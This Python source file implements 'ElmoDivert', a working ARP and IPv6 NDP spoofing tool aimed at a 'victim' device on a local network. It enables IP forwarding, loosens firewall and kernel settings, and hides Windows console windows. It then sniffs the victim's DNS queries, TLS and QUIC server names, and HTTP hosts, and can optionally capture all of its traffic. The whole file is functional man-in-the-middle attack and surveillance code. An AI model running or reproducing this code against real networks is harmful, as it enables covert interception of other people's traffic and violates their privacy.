import os
import subprocess
import threading
import time

from scapy.all import (
    ARP,
    AsyncSniffer,
    DNS,
    DNSQR,
    Ether,
    ICMPv6ND_NA,
    ICMPv6ND_NS,
    ICMPv6NDOptDstLLAddr,
    ICMPv6NDOptSrcLLAddr,
    IP,
    IPv6,
    Raw,
    TCP,
    UDP,
    get_if_addr,
    get_if_hwaddr,
    sendp,
    srp,
)

from constants import IS_LINUX, IS_WINDOWS
from networking.quic import (
    decrypt_quic_initial,
    extract_sni_from_handshake,
    reassemble_crypto,
)
from tools.utils import _find_cmd, _is_valid_ipv4, threaded

if IS_WINDOWS:
    from subprocess import CREATE_NO_WINDOW, STARTUPINFO, STARTF_USESHOWWINDOW, SW_HIDE


def _no_window_kwargs():
    if not IS_WINDOWS:
        return {}
    si = STARTUPINFO()
    si.dwFlags |= STARTF_USESHOWWINDOW
    si.wShowWindow = SW_HIDE
    return {'startupinfo': si, 'creationflags': CREATE_NO_WINDOW}


def _write_proc_file(path_str: str, value: str) -> bool:
    try:
        with open(path_str, 'w', encoding='utf-8') as f:
            f.write(f'{value}\n')
        return True
    except PermissionError as e:
        print(f"[IP Forwarding] Permission denied writing {path_str}: {e}")
        return False
    except OSError as e:
        print(f"[IP Forwarding] Failed writing {path_str}: {e}")
        return False


def _read_proc_file(path_str: str) -> str | None:
    try:
        with open(path_str, 'r', encoding='utf-8') as f:
            return f.read().strip()
    except OSError:
        return None


_DNS_QTYPES = {
    1: 'A',
    2: 'NS',
    5: 'CNAME',
    12: 'PTR',
    15: 'MX',
    16: 'TXT',
    28: 'AAAA',
    33: 'SRV',
    64: 'SVCB',
    65: 'HTTPS',
}

_WIN_ENABLED_WORDS = ('enabled', 'aktiviert', 'activé', 'habilitado', 'habilitada')


def _is_forwarding_word_enabled(text: str) -> bool:
    low = (text or '').lower()
    return any(w in low for w in _WIN_ENABLED_WORDS)


def _pick_link_local_or_first(addrs):
    for a in addrs or []:
        if a.lower().startswith('fe80:'):
            return a
    return addrs[0] if addrs else None


def _ensure_forward_firewall_rule(interface: str, allow: bool = True):
    """
    On Linux with active UFW / iptables / ip6tables (where DEFAULT_FORWARD_POLICY=DROP),
    add or remove a temporary FORWARD ACCEPT rule for hairpin forwarding on `interface`.
    Without this rule, forwarded DNS/HTTPS packets from a spoofed device get silently dropped.
    """
    if not IS_LINUX or not interface or interface == 'NULL':
        return

    rule = ['-i', interface, '-o', interface, '-j', 'ACCEPT']
    for tool in ('iptables', 'ip6tables'):
        cmd = _find_cmd(tool)
        try:
            check = subprocess.run(
                [cmd, '-C', 'FORWARD', *rule],
                check=False, capture_output=True, text=True
            )
            if allow:
                if check.returncode != 0:
                    res = subprocess.run(
                        [cmd, '-I', 'FORWARD', '1', *rule],
                        check=False, capture_output=True, text=True
                    )
                    if res.returncode == 0:
                        print(f"[Firewall] Added temporary {tool} FORWARD ACCEPT rule for '{interface}'.")
                    else:
                        print(f"[Firewall] Failed to add {tool} rule: {res.stderr.strip()}")
            else:
                while check.returncode == 0:
                    res = subprocess.run(
                        [cmd, '-D', 'FORWARD', *rule],
                        check=False, capture_output=True, text=True
                    )
                    if res.returncode != 0:
                        break
                    print(f"[Firewall] Removed temporary {tool} FORWARD ACCEPT rule for '{interface}'.")
                    check = subprocess.run(
                        [cmd, '-C', 'FORWARD', *rule],
                        check=False, capture_output=True, text=True
                    )
        except Exception as e:
            print(f"[Firewall] {tool} rule update failed: {e}")


class ElmoDivert:
    def __init__(
        self,
        victim_ip: str,
        gateway_ip: str,
        interface: str = "eth0",
        target_mbits: float = 2.0,
        victim_mac: str = None,
        router_mac: str = None,
        my_mac: str = None,
        my_ip: str = None,
        victim_ipv6_addrs: list[str] = None,
        gateway_ipv6_addrs: list[str] = None,
        callback=None,  # Callback(hostname: str | None, protocol: str | None) -> None
        capture_all_traffic: bool = False,
    ):
        self.victim_ip = victim_ip
        self.gateway_ip = gateway_ip
        self.interface = interface
        self.target_mbits = target_mbits
        self.victim_mac = victim_mac
        self.router_mac = router_mac
        self.my_mac = my_mac
        self.my_ip = my_ip
        self.victim_ipv6_addrs = list(victim_ipv6_addrs or [])
        self.gateway_ipv6_addrs = list(gateway_ipv6_addrs or [])
        self.callback = callback or (lambda h, p: None)
        self.capture_all_traffic = bool(capture_all_traffic)
        self.kill_device = False

        # Runtime controls
        self.divert_sleep = 0.0
        self._running = False
        self._spoof_thread = None
        self._capture_thread = None
        self._stop_event = threading.Event()
        self._state_lock = threading.Lock()
        self._ipv6_spoof_enabled = True
        self._restore_on_stop = True

        self._to_victim = None
        self._to_victim_broadcast = None
        self._to_router = None
        self._ndp_packets = []
        self._sniffer = None
        self._tls_buffers: dict[tuple, bytearray] = {}
        self._quic_buffers: dict[bytes, dict[int, bytes]] = {}
        self._recent_events: dict[tuple, float] = {}
        self._traffic_lock = threading.Lock()
        self._rx_bytes = 0
        self._tx_bytes = 0

    def get_and_reset_traffic_bytes(self) -> tuple[int, int]:
        """Return (download_bytes, upload_bytes) accumulated since last call and reset."""
        with self._traffic_lock:
            rx, tx = self._rx_bytes, self._tx_bytes
            self._rx_bytes = 0
            self._tx_bytes = 0
            return rx, tx

    def _record_traffic(self, pkt):
        """Count non-duplicated download/upload bytes for the watched device."""
        pkt_len = len(pkt)
        if pkt_len <= 0:
            return
        if pkt.haslayer(Ether) and self.victim_mac and self.my_mac:
            eth_src = pkt[Ether].src.upper()
            eth_dst = pkt[Ether].dst.upper()
            v_mac = self.victim_mac.upper()
            m_mac = self.my_mac.upper()
            if eth_src == v_mac and eth_dst == m_mac:
                with self._traffic_lock:
                    self._tx_bytes += pkt_len
                return
            if eth_src == m_mac and eth_dst == v_mac:
                with self._traffic_lock:
                    self._rx_bytes += pkt_len
                return
            return

        # L3 fallback (e.g. unit tests without Ethernet header)
        ip_layer = pkt[IP] if pkt.haslayer(IP) else (pkt[IPv6] if pkt.haslayer(IPv6) else None)
        if ip_layer is None:
            return
        src, dst = ip_layer.src, ip_layer.dst
        is_victim_src = (src == self.victim_ip) or (src in self.victim_ipv6_addrs)
        is_victim_dst = (dst == self.victim_ip) or (dst in self.victim_ipv6_addrs)
        if is_victim_src and not is_victim_dst:
            with self._traffic_lock:
                self._tx_bytes += pkt_len
        elif is_victim_dst and not is_victim_src:
            with self._traffic_lock:
                self._rx_bytes += pkt_len

    # ====================== IP FORWARDING (DUAL-STACK) ======================

    @staticmethod
    def is_ip_forwarding_enabled(interface: str) -> bool:
        """
        Check if IPv4 forwarding is enabled on the current OS.
        """
        if IS_LINUX:
            global_val = _read_proc_file('/proc/sys/net/ipv4/ip_forward')
            global_enabled = (global_val == '1')

            iface_enabled = True
            if interface and interface != 'NULL':
                iface_path = f'/proc/sys/net/ipv4/conf/{interface}/forwarding'
                if os.path.exists(iface_path):
                    iface_val = _read_proc_file(iface_path)
                    iface_enabled = (iface_val == '1')

            status = global_enabled and iface_enabled
            v6_val = _read_proc_file('/proc/sys/net/ipv6/conf/all/forwarding')
            v6_enabled = (v6_val == '1')
            print(
                f"[IP Forwarding Check] IPv4 Global: {'Enabled' if global_enabled else 'Disabled'} | "
                f"IPv4 '{interface}': {'Enabled' if iface_enabled else 'Disabled'} | "
                f"IPv6 Global: {'Enabled' if v6_enabled else 'Disabled'}"
            )
            return status

        registry_enabled = False
        interface_enabled = False

        try:
            result = subprocess.run(
                ['reg', 'query', 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters',
                 '/v', 'IPEnableRouter'],
                capture_output=True, text=True, check=False, **_no_window_kwargs()
            )
            if result.returncode == 0 and "0x1" in result.stdout:
                registry_enabled = True
        except Exception as e:
            print(f"[Check] Registry query failed: {e}")

        try:
            result = subprocess.run(
                ['netsh', 'interface', 'ipv4', 'show', 'interface', f'"{interface}"'],
                capture_output=True, text=True, check=False, **_no_window_kwargs()
            )
            if result.returncode == 0:
                for line in result.stdout.splitlines():
                    low = line.lower()
                    if ('forwarding' in low or 'weiterleitung' in low or 'transfert' in low or 'reenv' in low) and _is_forwarding_word_enabled(low):
                        interface_enabled = True
                        break
        except Exception as e:
            print(f"[Check] netsh ipv4 interface check failed: {e}")

        v6_enabled = False
        try:
            res6 = subprocess.run(
                ['netsh', 'interface', 'ipv6', 'show', 'interface', f'"{interface}"'],
                capture_output=True, text=True, check=False, **_no_window_kwargs()
            )
            if res6.returncode == 0:
                for line in res6.stdout.splitlines():
                    low = line.lower()
                    if ('forwarding' in low or 'weiterleitung' in low or 'transfert' in low or 'reenv' in low) and _is_forwarding_word_enabled(low):
                        v6_enabled = True
                        break
        except Exception as e:
            print(f"[Check] netsh ipv6 interface check failed: {e}")

        status = registry_enabled and interface_enabled
        print(
            f"[IP Forwarding Check] Registry: {'Enabled' if registry_enabled else 'Disabled'} | "
            f"IPv4 '{interface}': {'Enabled' if interface_enabled else 'Disabled'} | "
            f"IPv6 '{interface}': {'Enabled' if v6_enabled else 'Disabled'}"
        )

        return status

    @staticmethod
    def is_ipv6_forwarding_enabled(interface: str) -> bool:
        """Check whether IPv6 forwarding is actually active on the current OS/interface."""
        if IS_LINUX:
            global_val = _read_proc_file('/proc/sys/net/ipv6/conf/all/forwarding')
            if global_val != '1':
                return False
            if interface and interface != 'NULL':
                iface_path = f'/proc/sys/net/ipv6/conf/{interface}/forwarding'
                if os.path.exists(iface_path):
                    return _read_proc_file(iface_path) == '1'
            return True

        try:
            res6 = subprocess.run(
                ['netsh', 'interface', 'ipv6', 'show', 'interface', f'"{interface}"'],
                capture_output=True, text=True, check=False, **_no_window_kwargs()
            )
            if res6.returncode == 0:
                for line in res6.stdout.splitlines():
                    low = line.lower()
                    if (
                        'forwarding' in low
                        or 'weiterleitung' in low
                        or 'transfert' in low
                        or 'reenv' in low
                    ) and _is_forwarding_word_enabled(low):
                        return True
        except Exception as e:
            print(f"[Check] netsh ipv6 interface check failed: {e}")
        return False

    @staticmethod
    def enable_ip_forwarding(interface: str):
        """Enable dual-stack IPv4 + IPv6 forwarding and temporary firewall FORWARD rules."""
        print("Enabling dual-stack IP forwarding...")

        if IS_LINUX:
            # IPv4 forwarding
            ok_v4 = _write_proc_file('/proc/sys/net/ipv4/ip_forward', '1')
            if not ok_v4:
                try:
                    sysctl_cmd = _find_cmd('sysctl')
                    res = subprocess.run(
                        [sysctl_cmd, '-w', 'net.ipv4.ip_forward=1'],
                        check=False, capture_output=True, text=True
                    )
                    if res.returncode != 0:
                        print(f"[IP Forwarding] sysctl v4 fallback failed: {res.stderr.strip()}")
                except Exception as e:
                    print(f"[IP Forwarding] sysctl v4 fallback error: {e}")

            if interface and interface != 'NULL':
                iface_fwd = f'/proc/sys/net/ipv4/conf/{interface}/forwarding'
                if os.path.exists(iface_fwd):
                    _write_proc_file(iface_fwd, '1')
                iface_redir = f'/proc/sys/net/ipv4/conf/{interface}/send_redirects'
                if os.path.exists(iface_redir):
                    _write_proc_file(iface_redir, '0')
            all_redir = '/proc/sys/net/ipv4/conf/all/send_redirects'
            if os.path.exists(all_redir):
                _write_proc_file(all_redir, '0')
            if interface and interface != 'NULL':
                iface_rp = f'/proc/sys/net/ipv4/conf/{interface}/rp_filter'
                if os.path.exists(iface_rp):
                    _write_proc_file(iface_rp, '0')
            all_rp = '/proc/sys/net/ipv4/conf/all/rp_filter'
            if os.path.exists(all_rp):
                _write_proc_file(all_rp, '0')

            # IPv6 forwarding (set accept_ra=2 BEFORE enabling forwarding so default route stays!)
            if interface and interface != 'NULL':
                v6_accept_ra = f'/proc/sys/net/ipv6/conf/{interface}/accept_ra'
                if os.path.exists(v6_accept_ra):
                    _write_proc_file(v6_accept_ra, '2')

            ok_v6 = _write_proc_file('/proc/sys/net/ipv6/conf/all/forwarding', '1')
            if not ok_v6:
                try:
                    sysctl_cmd = _find_cmd('sysctl')
                    subprocess.run(
                        [sysctl_cmd, '-w', 'net.ipv6.conf.all.forwarding=1'],
                        check=False, capture_output=True, text=True
                    )
                except Exception:
                    pass

            if interface and interface != 'NULL':
                v6_iface_fwd = f'/proc/sys/net/ipv6/conf/{interface}/forwarding'
                if os.path.exists(v6_iface_fwd):
                    _write_proc_file(v6_iface_fwd, '1')

            # Ensure UFW / iptables / ip6tables FORWARD chain allows hairpin forwarding on iface
            _ensure_forward_firewall_rule(interface, allow=True)

            if ElmoDivert.is_ip_forwarding_enabled(interface):
                print("Dual-stack IP forwarding enabled.")
            else:
                print("Failed to enable IP forwarding. Run as root or with appropriate privileges.")
            return

        # Windows Registry method
        try:
            subprocess.run(
                ['reg', 'add', 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters',
                 '/v', 'IPEnableRouter', '/t', 'REG_DWORD', '/d', '1', '/f'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print("[1] Registry IPEnableRouter enabled")
        except Exception as e:
            print(f"[1] Failed to enable IP forwarding (registry): {e}")

        try:
            subprocess.run(
                ['netsh', 'interface', 'ipv4', 'set', 'interface', f'"{interface}"', 'forwarding=enabled'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print(f"[2] IPv4 interface '{interface}' forwarding enabled")
        except Exception as e:
            print(f"[2] Failed to enable IPv4 interface forwarding: {e}")

        try:
            subprocess.run(
                ['netsh', 'interface', 'ipv6', 'set', 'interface', f'"{interface}"', 'forwarding=enabled'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print(f"[3] IPv6 interface '{interface}' forwarding enabled")
        except Exception as e:
            print(f"[3] Failed to enable IPv6 interface forwarding: {e}")

        time.sleep(0.5)
        if ElmoDivert.is_ip_forwarding_enabled(interface):
            print("IP forwarding appears to be enabled.")
        else:
            print("IP forwarding may still need a system reboot to take effect.")

    @staticmethod
    def disable_ip_forwarding(interface: str):
        """Disable dual-stack IPv4 + IPv6 forwarding and remove temporary firewall rules."""
        print("Disabling dual-stack IP forwarding...")

        if IS_LINUX:
            ok_v4 = _write_proc_file('/proc/sys/net/ipv4/ip_forward', '0')
            if not ok_v4:
                try:
                    sysctl_cmd = _find_cmd('sysctl')
                    res = subprocess.run(
                        [sysctl_cmd, '-w', 'net.ipv4.ip_forward=0'],
                        check=False, capture_output=True, text=True
                    )
                    if res.returncode != 0:
                        print(f"[IP Forwarding] sysctl fallback failed: {res.stderr.strip()}")
                except Exception as e:
                    print(f"[IP Forwarding] sysctl fallback error: {e}")

            if interface and interface != 'NULL':
                iface_fwd = f'/proc/sys/net/ipv4/conf/{interface}/forwarding'
                if os.path.exists(iface_fwd):
                    _write_proc_file(iface_fwd, '0')

            _write_proc_file('/proc/sys/net/ipv6/conf/all/forwarding', '0')
            if interface and interface != 'NULL':
                v6_iface_fwd = f'/proc/sys/net/ipv6/conf/{interface}/forwarding'
                if os.path.exists(v6_iface_fwd):
                    _write_proc_file(v6_iface_fwd, '0')

            _ensure_forward_firewall_rule(interface, allow=False)
            return

        try:
            subprocess.run(
                ['reg', 'add', 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters',
                 '/v', 'IPEnableRouter', '/t', 'REG_DWORD', '/d', '0', '/f'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print("[1] Registry IPEnableRouter disabled")
        except Exception as e:
            print(f"[1] Failed to disable IP forwarding (registry): {e}")

        try:
            subprocess.run(
                ['netsh', 'interface', 'ipv4', 'set', 'interface', f'"{interface}"', 'forwarding=disabled'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print(f"[2] IPv4 interface '{interface}' forwarding disabled")
        except Exception as e:
            print(f"[2] Failed to disable IPv4 interface forwarding: {e}")

        try:
            subprocess.run(
                ['netsh', 'interface', 'ipv6', 'set', 'interface', f'"{interface}"', 'forwarding=disabled'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print(f"[3] IPv6 interface '{interface}' forwarding disabled")
        except Exception as e:
            print(f"[3] Failed to disable IPv6 interface forwarding: {e}")

    # ====================== ARP + NDP SPOOFING & RESTORE ======================

    def _build_ndp_packets(self, restore: bool = False):
        packets = []
        if not (self.victim_mac and self.router_mac and self.victim_ipv6_addrs and self.gateway_ipv6_addrs):
            return packets

        victim_dst = _pick_link_local_or_first(self.victim_ipv6_addrs)
        router_dst = _pick_link_local_or_first(self.gateway_ipv6_addrs)
        if not victim_dst or not router_dst:
            return packets

        ll_for_victim = self.router_mac if restore else self.my_mac
        for gw_v6 in self.gateway_ipv6_addrs:
            packets.append(
                Ether(dst=self.victim_mac)
                / IPv6(src=gw_v6, dst=victim_dst)
                / ICMPv6ND_NA(tgt=gw_v6, R=1, S=1, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=ll_for_victim)
            )

        ll_for_router = self.victim_mac if restore else self.my_mac
        for v_v6 in self.victim_ipv6_addrs:
            packets.append(
                Ether(dst=self.router_mac)
                / IPv6(src=v_v6, dst=router_dst)
                / ICMPv6ND_NA(tgt=v_v6, R=0, S=1, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=ll_for_router)
            )

        return packets

    def _build_arp_packets(self):
        if not self.my_mac:
            self.my_mac = get_if_hwaddr(self.interface)

        self._to_victim = None
        self._to_victim_broadcast = None
        self._to_router = None

        if _is_valid_ipv4(self.victim_ip) and _is_valid_ipv4(self.gateway_ip):
            self._to_victim = Ether(dst=self.victim_mac) / ARP(
                op=2, psrc=self.gateway_ip, hwsrc=self.my_mac,
                hwdst=self.victim_mac, pdst=self.victim_ip
            )
            self._to_victim_broadcast = Ether(dst=self.victim_mac) / ARP(
                op=1, psrc=self.gateway_ip, hwsrc=self.my_mac,
                hwdst=self.victim_mac, pdst=self.victim_ip
            )
            self._to_router = Ether(dst=self.router_mac) / ARP(
                op=2, psrc=self.victim_ip, hwsrc=self.my_mac,
                hwdst=self.router_mac, pdst=self.gateway_ip
            )

        self._ndp_packets = self._build_ndp_packets(restore=False) if self._ipv6_spoof_enabled else []

    def _restore_arp(self):
        if not self.interface or self.interface == 'NULL':
            return
        if not (self.victim_mac and self.router_mac):
            return

        restore_packets = []
        if _is_valid_ipv4(self.victim_ip) and _is_valid_ipv4(self.gateway_ip):
            restore_packets.append(
                Ether(dst=self.victim_mac) / ARP(
                    op=2, psrc=self.gateway_ip, hwsrc=self.router_mac,
                    hwdst=self.victim_mac, pdst=self.victim_ip
                )
            )
            restore_packets.append(
                Ether(dst=self.router_mac) / ARP(
                    op=2, psrc=self.victim_ip, hwsrc=self.victim_mac,
                    hwdst=self.router_mac, pdst=self.gateway_ip
                )
            )

        if self._ipv6_spoof_enabled:
            restore_packets.extend(self._build_ndp_packets(restore=True))

        try:
            for _ in range(3):
                for pkt in restore_packets:
                    sendp(pkt, iface=self.interface, verbose=0)
        except Exception as e:
            print(f"[ElmoDivert] ARP/NDP restore error: {e}")

    def _arp_spoof_worker(self):
        if not self._to_victim and not self._ndp_packets:
            self._build_arp_packets()

        print("Dual-stack ARP/NDP spoofing started...")
        while not self._stop_event.is_set():
            try:
                if self._to_victim is not None:
                    sendp(self._to_victim, iface=self.interface, verbose=0)
                if self._to_victim_broadcast is not None:
                    sendp(self._to_victim_broadcast, iface=self.interface, verbose=0)
                if self._to_router is not None:
                    sendp(self._to_router, iface=self.interface, verbose=0)
                for pkt in self._ndp_packets:
                    sendp(pkt, iface=self.interface, verbose=0)
            except PermissionError as e:
                print(f"[ARP/NDP spoof permission error] {e}")
                break
            except Exception as e:
                print(f"[ARP/NDP spoof error] {e}")
            self._stop_event.wait(0.75)

    def is_same_segment(self, timeout: float = 1.5) -> bool:
        """
        Pre-flight check: verify the victim responds on the local L2 segment
        (via ARP for IPv4 with broadcast + unicast fallback, or ICMPv6 Neighbor
        Solicitation for IPv6-only devices).
        """
        if not self.my_mac:
            self.my_mac = get_if_hwaddr(self.interface)

        if _is_valid_ipv4(self.victim_ip):
            src_ip = self.my_ip
            if not _is_valid_ipv4(src_ip):
                try:
                    cand = get_if_addr(self.interface)
                    if _is_valid_ipv4(cand) and not cand.startswith('127.'):
                        src_ip = cand
                except Exception:
                    src_ip = None

            arp_kwargs = {'op': 1, 'hwsrc': self.my_mac, 'pdst': self.victim_ip}
            if _is_valid_ipv4(src_ip):
                arp_kwargs['psrc'] = src_ip

            probes = [Ether(dst='FF:FF:FF:FF:FF:FF') / ARP(**arp_kwargs)]
            if self.victim_mac and self.victim_mac.upper() != 'FF:FF:FF:FF:FF:FF':
                probes.append(Ether(dst=self.victim_mac) / ARP(**arp_kwargs))

            for probe in probes:
                try:
                    answered, _ = srp(probe, iface=self.interface, timeout=timeout, verbose=0)
                except Exception as e:
                    print(f"[is_same_segment] probe failed: {e}")
                    return False

                for _, reply in answered:
                    if not reply.haslayer(ARP):
                        continue
                    replying_mac = reply[ARP].hwsrc.upper()
                    if self.victim_mac and replying_mac == self.victim_mac.upper():
                        return True
                    if not self.victim_mac:
                        return True
            return False

        # IPv6-only probe via ICMPv6 Neighbor Solicitation
        target_v6 = _pick_link_local_or_first(self.victim_ipv6_addrs)
        if not target_v6:
            return False
        probe_v6 = (
            Ether(dst=self.victim_mac or '33:33:00:00:00:01')
            / IPv6(dst=target_v6)
            / ICMPv6ND_NS(tgt=target_v6)
            / ICMPv6NDOptSrcLLAddr(lladdr=self.my_mac)
        )
        try:
            answered, _ = srp(probe_v6, iface=self.interface, timeout=timeout, verbose=0)
        except Exception as e:
            print(f"[is_same_segment] IPv6 probe failed: {e}")
            return False

        for _, reply in answered:
            if reply.haslayer(Ether):
                if not self.victim_mac or reply[Ether].src.upper() == self.victim_mac.upper():
                    return True
        return False

    def _extract_sni(self, payload: bytes) -> str | None:
        try:
            if len(payload) < 43 or payload[0] != 0x16:
                return None
            pos = 5
            if payload[pos] != 1:
                return None
            pos += 4
            pos += 2 + 32
            if pos >= len(payload):
                return None
            pos += 1 + payload[pos]
            if pos + 2 > len(payload):
                return None
            pos += 2 + int.from_bytes(payload[pos:pos + 2], 'big')
            if pos >= len(payload):
                return None
            pos += 1 + payload[pos]

            if pos + 2 > len(payload):
                return None
            ext_len = int.from_bytes(payload[pos:pos + 2], 'big')
            pos += 2
            end = min(pos + ext_len, len(payload))

            while pos < end:
                if pos + 4 > end:
                    break
                ext_type = int.from_bytes(payload[pos:pos + 2], 'big')
                ext_size = int.from_bytes(payload[pos + 2:pos + 4], 'big')
                pos += 4

                if ext_type == 0x0000:
                    if pos + 5 > end:
                        return None
                    name_len = int.from_bytes(payload[pos + 3:pos + 5], 'big')
                    if pos + 5 + name_len > end:
                        return None
                    sni = payload[pos + 5:pos + 5 + name_len].decode('utf-8', errors='ignore')
                    return sni or None
                pos += ext_size
        except Exception:
            pass
        return None

    def _process_packet(self, pkt):
        if self._stop_event.is_set():
            return

        self._record_traffic(pkt)

        hostname = None
        protocol = "UNKNOWN"

        ip_layer = pkt[IP] if pkt.haslayer(IP) else (pkt[IPv6] if pkt.haslayer(IPv6) else None)
        ip_ver = 'IPv6' if pkt.haslayer(IPv6) else ('IPv4' if pkt.haslayer(IP) else '')
        ver_tag = f' ({ip_ver})' if ip_ver else ''

        if pkt.haslayer(DNS) and pkt[DNS].qd:
            try:
                qd = pkt[DNSQR]
                qname = qd.qname.decode('utf-8', errors='ignore').rstrip('.')
                if qname:
                    qtype = getattr(qd, 'qtype', None)
                    qtype_name = _DNS_QTYPES.get(qtype)
                    if ip_ver and qtype_name:
                        protocol = f"DNS ({ip_ver} · {qtype_name})"
                    elif qtype_name:
                        protocol = f"DNS ({qtype_name})"
                    else:
                        protocol = f"DNS{ver_tag}"
                    hostname = qname
            except Exception:
                pass

        elif pkt.haslayer(TCP) and pkt[TCP].dport in (443, 853):
            try:
                dport = pkt[TCP].dport
                payload = bytes(pkt[Raw].load) if pkt.haslayer(Raw) else bytes(pkt[TCP].payload)
                if payload:
                    sni = self._extract_sni(payload)
                    if not sni and ip_layer is not None:
                        # Support both IPv4 and IPv6 multi-segment TLS ClientHello reassembly
                        flow_key = (ip_layer.src, pkt[TCP].sport, ip_layer.dst, dport)
                        buf = self._tls_buffers.get(flow_key)
                        if payload[0] == 0x16 and len(payload) >= 6 and payload[5] == 1:
                            buf = bytearray(payload)
                            self._tls_buffers[flow_key] = buf
                        elif buf is not None:
                            buf.extend(payload)
                            sni = self._extract_sni(bytes(buf))
                            if sni or len(buf) > 4096:
                                self._tls_buffers.pop(flow_key, None)
                        if len(self._tls_buffers) > 128:
                            self._tls_buffers.clear()
                    if sni:
                        base = "DoT" if dport == 853 else "HTTPS"
                        hostname, protocol = sni, f"{base}{ver_tag}"
            except Exception:
                pass

        elif pkt.haslayer(UDP) and pkt[UDP].dport == 443:
            try:
                payload = bytes(pkt[Raw].load) if pkt.haslayer(Raw) else bytes(pkt[UDP].payload)
                if payload:
                    res = decrypt_quic_initial(payload)
                    if res is not None:
                        dcid, segments = res
                        seg_map = self._quic_buffers.get(dcid)
                        if seg_map is None:
                            if len(self._quic_buffers) >= 128:
                                self._quic_buffers.clear()
                            seg_map = {}
                            self._quic_buffers[dcid] = seg_map
                        for offset, chunk in segments:
                            seg_map[offset] = chunk
                        hs = reassemble_crypto(seg_map)
                        sni = extract_sni_from_handshake(hs) if hs else None
                        if sni:
                            self._quic_buffers.pop(dcid, None)
                            hostname, protocol = sni, f"QUIC{ver_tag}"
                        elif len(hs) > 4096:
                            self._quic_buffers.pop(dcid, None)
            except Exception:
                pass

        elif pkt.haslayer(TCP) and pkt[TCP].dport == 80:
            try:
                payload = bytes(pkt[Raw].load) if pkt.haslayer(Raw) else bytes(pkt[TCP].payload)
                if payload and payload.startswith((b'GET', b'POST', b'HEAD', b'PUT', b'DELETE', b'PATCH')):
                    host_line = next(
                        (l for l in payload.split(b'\r\n') if l.lower().startswith(b'host:')),
                        None
                    )
                    if host_line:
                        hostname = host_line.split(b':', 1)[1].strip().decode(errors='ignore')
                        if hostname:
                            protocol = f"HTTP{ver_tag}"
            except Exception:
                pass

        if hostname and self.callback:
            # Deduplicate twin frames (incoming from victim + forwarded to router on same iface)
            now = time.monotonic()
            event_key = (protocol, hostname)
            last_seen = self._recent_events.get(event_key, 0.0)
            if now - last_seen < 1.0:
                return
            self._recent_events[event_key] = now
            if len(self._recent_events) > 256:
                self._recent_events.clear()
            print(f"[ElmoDivert] {protocol} → {hostname}")
            self.callback(hostname, protocol)

    def _build_capture_filter(self) -> str:
        """
        Prefer filtering by victim MAC so BOTH IPv4 and rotating IPv6 privacy
        addresses are captured seamlessly.
        """
        if self.victim_mac and self.victim_mac.upper() != 'FF:FF:FF:FF:FF:FF':
            if self.capture_all_traffic:
                return f"ether host {self.victim_mac.lower()}"
            return f"ether host {self.victim_mac.lower()} and (port 53 or port 443 or port 80 or port 853)"
        if self.capture_all_traffic:
            return f"host {self.victim_ip}"
        return f"host {self.victim_ip} and (port 53 or port 443 or port 80 or port 853)"

    def _capture_worker(self):
        filter_str = self._build_capture_filter()
        print(f"Starting dual-stack capture on {self.interface} ({filter_str})...")

        try:
            self._sniffer = AsyncSniffer(
                filter=filter_str,
                prn=self._process_packet,
                store=0,
                iface=self.interface,
            )
            self._sniffer.start()
            self._stop_event.wait()
        except Exception as e:
            print(f"Capture error: {e}")
        finally:
            if self._sniffer is not None:
                try:
                    self._sniffer.stop()
                except Exception:
                    pass
                self._sniffer = None
            print("Capture stopped.")

    def start(self):
        with self._state_lock:
            if self._running:
                print("Already running.")
                return

            self._stop_event.clear()
            if not ElmoDivert.is_ip_forwarding_enabled(self.interface) or (
                IS_LINUX and not ElmoDivert.is_ipv6_forwarding_enabled(self.interface)
            ):
                ElmoDivert.enable_ip_forwarding(self.interface)
            else:
                # Always ensure temporary firewall FORWARD rule is present even if forwarding was already on
                _ensure_forward_firewall_rule(self.interface, allow=True)

            self._ipv6_spoof_enabled = ElmoDivert.is_ipv6_forwarding_enabled(self.interface)
            if not self._ipv6_spoof_enabled:
                print(
                    f"[ElmoDivert] IPv6 forwarding is not active on '{self.interface}'; "
                    "skipping IPv6 NDP spoofing to avoid breaking IPv6 DNS."
                )

            self._spoof_thread = threading.Thread(target=self._arp_spoof_worker, daemon=True)
            self._capture_thread = threading.Thread(target=self._capture_worker, daemon=True)

            self._spoof_thread.start()
            self._capture_thread.start()

            self._running = True
            print("ElmoDivert started.")

    def _stop_impl(self, restore: bool = True):
        with self._state_lock:
            if not self._running:
                return
            self._stop_event.set()
            capture_t = self._capture_thread
            spoof_t = self._spoof_thread

        print("Stopping ElmoDivert...")
        if capture_t and capture_t.is_alive() and capture_t is not threading.current_thread():
            capture_t.join(timeout=3)
        if spoof_t and spoof_t.is_alive() and spoof_t is not threading.current_thread():
            spoof_t.join(timeout=3)

        if restore:
            self._restore_arp()

        with self._state_lock:
            self._running = False

        print("ElmoDivert stopped.")
        if self.callback:
            try:
                self.callback(None, None)
            except Exception:
                pass

    @threaded
    def stop(self, restore: bool = True):
        self._stop_impl(restore=restore)

    def is_running(self) -> bool:
        with self._state_lock:
            return self._running
